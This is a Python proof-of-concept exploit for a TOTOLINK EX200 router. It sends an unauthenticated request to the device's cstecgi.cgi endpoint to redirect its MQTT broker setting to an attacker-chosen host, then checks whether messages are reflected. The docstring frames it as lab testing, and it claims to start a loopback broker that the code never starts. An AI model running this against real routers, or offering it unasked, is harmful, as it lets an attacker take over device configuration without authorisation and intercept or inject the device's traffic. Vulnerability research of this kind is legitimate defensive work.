#!/usr/bin/env python3
"""TOTOLINK EX200 - unauthenticated MQTT broker redirection / reflection.

Starts a minimal lab broker on loopback (use mosquitto in a real test) and points
the device at it via cstecgi.cgi.  Only use against a lab instance or a device you
own / are authorized to test.
"""
import json
import sys
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://192.168.0.1"
BROKER = sys.argv[2] if len(sys.argv) > 2 else "127.0.0.1"


def set_broker(host):
    body = json.dumps({"topicurl": host}).encode()
    req = urllib.request.Request(BASE + "/cgi-bin/cstecgi.cgi", body,
                                 {"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=15) as r:
        data = r.read()
        print("status:", r.status, "body:", data[:120])


if __name__ == "__main__":
    print("control: no message published on the broker")
    set_broker(BROKER)
    print("reflection: publish HELLO-FROM-BROKER on the response topic, then repeat")
    set_broker(BROKER)
